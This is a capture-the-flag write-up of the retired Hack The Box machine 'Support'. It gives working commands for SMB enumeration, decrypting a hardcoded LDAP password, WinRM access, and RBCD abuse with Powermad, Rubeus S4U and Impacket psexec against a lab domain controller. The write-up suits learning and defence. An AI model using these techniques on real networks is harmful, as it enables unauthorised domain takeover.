---
title: "HTB Support - Writeup"
date: 2026-12-01
summary: "From an anonymous SMB share to a recovered LDAP password, a support account, and RBCD against the domain controller."
category: "Hack The Box"
os: "Windows"
difficulty: "Easy"
tags: ["htb", "windows", "active-directory", "smb", "ldap", "rbcd", "kerberos"]
status: "retired"
draft: false
---

Support is an Easy Windows machine from Hack The Box. The initial foothold came from a tool left in an SMB share. That tool contained an encrypted password, which led to LDAP access and eventually a domain user. From there, BloodHound revealed a permission that could be abused through resource-based constrained delegation (RBCD) to reach the domain controller.

I used this IP while solving the machine:

```text
10.129.30.59
```

## Attack Path

1. Enumerate the domain controller and find an SMB share accessible without credentials.
2. Download `UserInfo.exe.zip` and inspect the .NET executable with dnSpy.
3. Decrypt the LDAP password stored in the executable.
4. Query Active Directory over LDAP and recover the `support` user's password from its `info` attribute.
5. Log in as `support` over WinRM and use BloodHound to find `GenericAll` over the domain controller.
6. Create a computer account, configure RBCD on the DC, and impersonate `Administrator` to access the machine through SMB.

## Enumeration

I added `support.htb` to `/etc/hosts` and started with an Nmap scan:

```bash
nmap 10.129.30.59 -sVC -T5 -Pn
```

The important results were:

```text
PORT     STATE SERVICE
53/tcp   open  domain
88/tcp   open  kerberos-sec
135/tcp  open  msrpc
139/tcp  open  netbios-ssn
389/tcp  open  ldap
445/tcp  open  microsoft-ds
464/tcp  open  kpasswd5
593/tcp  open  ncacn_http
636/tcp  open  tcpwrapped
3268/tcp open  ldap
3269/tcp open  tcpwrapped
5985/tcp open  http

LDAP domain: support.htb
Host: DC
SMB signing: enabled and required
```

With Kerberos, LDAP, SMB, and WinRM exposed, this looked like an Active Directory domain controller. I decided to check SMB first.

### An anonymous SMB share

Listing the shares without a password worked:

```bash
smbclient -N -L //10.129.30.59
```

```text
Sharename       Type  Comment
---------       ----  -------
ADMIN$          Disk  Remote Admin
C$              Disk  Default share
IPC$            IPC   Remote IPC
NETLOGON        Disk  Logon server share
support-tools   Disk  support staff tools
SYSVOL          Disk  Logon server share
```

The `support-tools` share wasn't a default Windows share, so I checked its contents:

```bash
smbclient -N //10.129.30.59/support-tools
```

```text
smb: \> ls
7-ZipPortable_21.07.paf.exe
npp.8.4.1.portable.x64.zip
putty.exe
SysinternalsSuite.zip
UserInfo.exe.zip
windirstat1_1_2_setup.exe
WiresharkPortable64_3.6.5.paf.exe
```

Most of those were familiar public tools. `UserInfo.exe.zip` was the one that stood out, so I downloaded it for a closer look.

```text
smb: \> get UserInfo.exe.zip
```

## Inspecting UserInfo.exe

After extracting the archive, I opened the executable in dnSpy. It's a .NET application, which made it possible to look through its decompiled code.

I found a class called `Protected` with a `getPassword()` method. It decoded a Base64 string, XORed each byte with a repeating key, and applied another XOR with `223`:

```csharp
public static string getPassword()
{
    byte[] array = Convert.FromBase64String(Protected.enc_password);
    byte[] array2 = array;

    for (int i = 0; i < array.Length; i++)
    {
        array2[i] = (array[i] ^ Protected.key[i % Protected.key.Length] ^ 223);
    }

    return Encoding.Default.GetString(array2);
}

private static string enc_password = "0Nv32PTwgYjzg9/8j5TbmvPd3e7WhtWWyuPsyO76/Y+U193E";
private static byte[] key = Encoding.ASCII.GetBytes("armando");
```

That wasn't strong encryption. Everything needed to reverse it was already inside the program. Here's a small Python version of the same routine:

```python
import base64

encrypted = base64.b64decode("0Nv32PTwgYjzg9/8j5TbmvPd3e7WhtWWyuPsyO76/Y+U193E")
key = b"armando"

password = bytes(
    value ^ key[i % len(key)] ^ 223
    for i, value in enumerate(encrypted)
)

print(password.decode())
```

```text
nvEfEK16^1aM4$e7AclUf8x$tRWxPWO1%lmz
```

I also noticed this password was used by another function to authenticate for LDAP queries. That gave me somewhere to try it.

## LDAP Enumeration

The executable used the `ldap@support.htb` account, so I tried an authenticated search against the domain:

```bash
ldapsearch -H ldap://support.htb \
  -D 'ldap@support.htb' \
  -w 'nvEfEK16^1aM4$e7AclUf8x$tRWxPWO1%lmz' \
  -b 'DC=support,DC=htb' '(objectClass=*)'
```

It returned quite a lot of information, including a `CN=Users` container. I narrowed the search to that container:

```bash
ldapsearch -H ldap://support.htb \
  -D 'ldap@support.htb' \
  -w 'nvEfEK16^1aM4$e7AclUf8x$tRWxPWO1%lmz' \
  -b 'CN=Users,DC=support,DC=htb' '(objectClass=*)'
```

While going through the results, the `support` account caught my attention. Its `info` attribute contained a value that looked suspiciously like a password:

```ldif
dn: CN=support,CN=Users,DC=support,DC=htb
cn: support
info: Ironside47pleasure40Watchful
memberOf: CN=Shared Support Accounts,CN=Users,DC=support,DC=htb
memberOf: CN=Remote Management Users,CN=Builtin,DC=support,DC=htb
```

That was a pretty bad place to store a password. LDAP attributes like `info` can be readable to accounts that have no reason to see someone's credentials.

The group membership was useful too. `support` belonged to **Remote Management Users**, and WinRM was already open on port 5985. I tried the recovered credentials with Evil-WinRM and got a shell as `support`, along with the user flag.

```bash
evil-winrm -i 10.129.30.59 -u support -p 'Ironside47pleasure40Watchful'
```

## BloodHound: Finding a Path to the DC

Now that I had a domain user, I used SharpHound to collect Active Directory information and explored it in BloodHound.

<figure>
  <img src="../../images/support/bloodhound-overview.png" alt="BloodHound showing support as a member of Shared Support Accounts, which has GenericAll on DC.SUPPORT.HTB" width="1043" height="1068" loading="lazy" decoding="async" />
  <figcaption><em>The support account inherits permissions from the Shared Support Accounts group.</em></figcaption>
</figure>

The interesting path was:

```text
support@SUPPORT.HTB
  -> MemberOf -> SHARED SUPPORT ACCOUNTS@SUPPORT.HTB
  -> GenericAll -> DC.SUPPORT.HTB
```

<figure>
  <img src="../../images/support/bloodhound-genericall.png" alt="BloodHound path from support through Shared Support Accounts to GenericAll over the DC computer object" width="1582" height="269" loading="lazy" decoding="async" />
  <figcaption><em>GenericAll over the domain controller's computer object was the privilege escalation path.</em></figcaption>
</figure>

`GenericAll` gives full control over the *computer object in Active Directory*. It doesn't immediately give me a shell as `Administrator`, but it lets me modify attributes on that object. One of the things I could change was the RBCD configuration.

## Privilege Escalation: Resource-Based Constrained Delegation

RBCD lets a target computer specify which other security principals are allowed to act on behalf of users when accessing its services. Here, I could control that list on the DC computer object.

The idea was to create a computer account that I controlled, allow it to delegate to the DC, and then use Kerberos S4U requests to obtain a service ticket as `Administrator` for a service running on the DC.

### Checking the requirements

I needed a few things to line up:

1. A domain account that could create a computer account.
2. A nonzero `ms-DS-MachineAccountQuota`, unless another account-creation permission was available.
3. Permission to change the target computer's delegation settings, which the `GenericAll` edge provided.

From the Evil-WinRM session, I checked the machine account quota:

```powershell
Get-ADObject (Get-ADDomain).DistinguishedName -Property 'ms-DS-MachineAccountQuota'
```

```text
DistinguishedName         : DC=support,DC=htb
ms-DS-MachineAccountQuota : 10
```

That meant a regular authenticated domain user could create a computer account under the domain's default quota.

Before changing anything, I checked whether the target already had an RBCD configuration:

```powershell
Get-DomainComputer DC | Select-Object Name, msds-allowedtoactonbehalfofotheridentity
```

```text
name  msds-allowedtoactonbehalfofotheridentity
----  ----------------------------------------
DC
```

The attribute was empty, so I went ahead with the setup.

### Creating a computer account

I imported Powermad and created a machine account named `FAKE-COMP01` with a password I knew:

```powershell
. .\powermad.ps1

New-MachineAccount -MachineAccount FAKE-COMP01 `
  -Password $(ConvertTo-SecureString 'Password123' -AsPlainText -Force)
```

```text
[+] Machine account FAKE-COMP01 added
```

I checked the new account in Active Directory:

```powershell
Get-ADComputer -Identity FAKE-COMP01
```

```text
Name              : FAKE-COMP01
SamAccountName    : FAKE-COMP01$
DNSHostName       : FAKE-COMP01.support.htb
Enabled           : True
SID               : S-1-5-21-1677581083-3380853377-188903654-6101
```

### Allowing the new account to delegate to the DC

I used the Active Directory module's `Set-ADComputer` command to set `PrincipalsAllowedToDelegateToAccount`. This updates the underlying `msDS-AllowedToActOnBehalfOfOtherIdentity` attribute on the DC computer object.

```powershell
Set-ADComputer -Identity DC -PrincipalsAllowedToDelegateToAccount FAKE-COMP01$
```

To confirm the change, I queried the target again:

```powershell
Get-ADComputer -Identity DC -Properties PrincipalsAllowedToDelegateToAccount
```

<figure>
  <img src="../../images/support/rbcd-principals.png" alt="PowerShell showing FAKE-COMP01 in PrincipalsAllowedToDelegateToAccount on the DC computer object" width="988" height="410" loading="lazy" decoding="async" />
  <figcaption><em>FAKE-COMP01 is listed as a principal allowed to delegate to the DC.</em></figcaption>
</figure>

I also checked the raw attribute through PowerView:

```powershell
Get-DomainComputer DC | Select-Object msds-allowedtoactonbehalfofotheridentity
```

<figure>
  <img src="../../images/support/rbcd-attribute.png" alt="PowerView output showing that the DC's msDS-AllowedToActOnBehalfOfOtherIdentity attribute now contains bytes" width="981" height="259" loading="lazy" decoding="async" />
  <figcaption><em>The previously empty RBCD attribute now contains a security descriptor.</em></figcaption>
</figure>

That value is stored as a binary security descriptor. To inspect its access control list, I converted the bytes into a `RawSecurityDescriptor` object:

```powershell
$RawBytes = Get-DomainComputer DC -Properties 'msds-allowedtoactonbehalfofotheridentity' |
  Select-Object -ExpandProperty 'msds-allowedtoactonbehalfofotheridentity'

$Descriptor = New-Object Security.AccessControl.RawSecurityDescriptor -ArgumentList $RawBytes, 0

$Descriptor
$Descriptor.DiscretionaryAcl
```

With the RBCD settings in place, I could move on to getting a Kerberos service ticket.

### Using Rubeus to impersonate Administrator

First, I used Rubeus to calculate the Kerberos keys for the machine account password:

```powershell
.\Rubeus.exe hash /password:Password123 /user:FAKE-COMP01$ /domain:support.htb
```

The output included the following RC4 key:

```text
rc4_hmac : 58A478135A93AC3BF058A5EA0E8FDB71
```

Then I requested a ticket for `Administrator` to the DC's CIFS service:

```powershell
.\Rubeus.exe s4u /user:FAKE-COMP01$ /rc4:58A478135A93AC3BF058A5EA0E8FDB71 /impersonateuser:Administrator /msdsspn:cifs/dc.support.htb /domain:support.htb /ptt /nowrap
```

Rubeus showed both S4U steps succeeding:

```text
[+] TGT request successful!
[+] S4U2self success!
[+] S4U2proxy success!
```

The two S4U requests are the important part:

- **S4U2Self** obtains a ticket representing the user I want to impersonate, in this case `Administrator`, to the controlled machine account.
- **S4U2Proxy** uses that ticket and the RBCD permission to request a service ticket for `Administrator` to `cifs/dc.support.htb`.

I chose `cifs` because the next step was accessing the DC over SMB. The output contained a Base64-encoded `.kirbi` ticket for that target service. I've left the full ticket blob out of the writeup since the commands and the success messages are the useful parts.

### Using the ticket from Linux

I copied the final Base64 ticket from the S4U2Proxy output to my attacking machine and saved it as `ticket.kirbi.b64`. Then I decoded it and converted it to a Kerberos credential cache with Impacket:

```bash
base64 -d ticket.kirbi.b64 > ticket.kirbi
ticketConverter.py ticket.kirbi ticket.ccache
```

Before connecting, I made sure `dc.support.htb` resolved to the target IP in `/etc/hosts`. Then I told Impacket to use the converted ticket:

```bash
KRB5CCNAME=ticket.ccache psexec.py support.htb/administrator@dc.support.htb -k -no-pass
```

```text
[*] Requesting shares on dc.support.htb.....
[*] Found writable share ADMIN$
[*] Uploading file icxjPWtC.exe
[*] Opening SVCManager on dc.support.htb.....
[*] Creating service EfQn on dc.support.htb.....
[*] Starting service EfQn.....

Microsoft Windows [Version 10.0.20348.859]
C:\Windows\system32>
```

That was the final step. The ticket let me authenticate to SMB as `Administrator`, and PsExec gave me a shell on the domain controller.

## What I Took Away

- **The SMB share was the entry point.** The tools themselves looked harmless, but one custom executable was enough to expose an LDAP account password.
- **Encoding and XOR didn't protect the credential.** The key and decoding logic were both inside the application, so reversing the password was straightforward.
- **LDAP can expose more than usernames.** The `info` attribute on the `support` account contained a working password, and its group memberships pointed me toward WinRM.
- **The BloodHound edge mattered more than the account name.** The `support` user wasn't an administrator, but membership in `Shared Support Accounts` gave it control over the DC computer object.
- **RBCD turned object control into access.** By creating a machine account and changing the delegation setting, I could request a service ticket as `Administrator` for the DC's SMB service.

Support was a nice example of how small Active Directory mistakes can stack up. An exposed internal tool, a password in an LDAP attribute, and an overly permissive computer object were enough to go from anonymous SMB access to the domain controller.
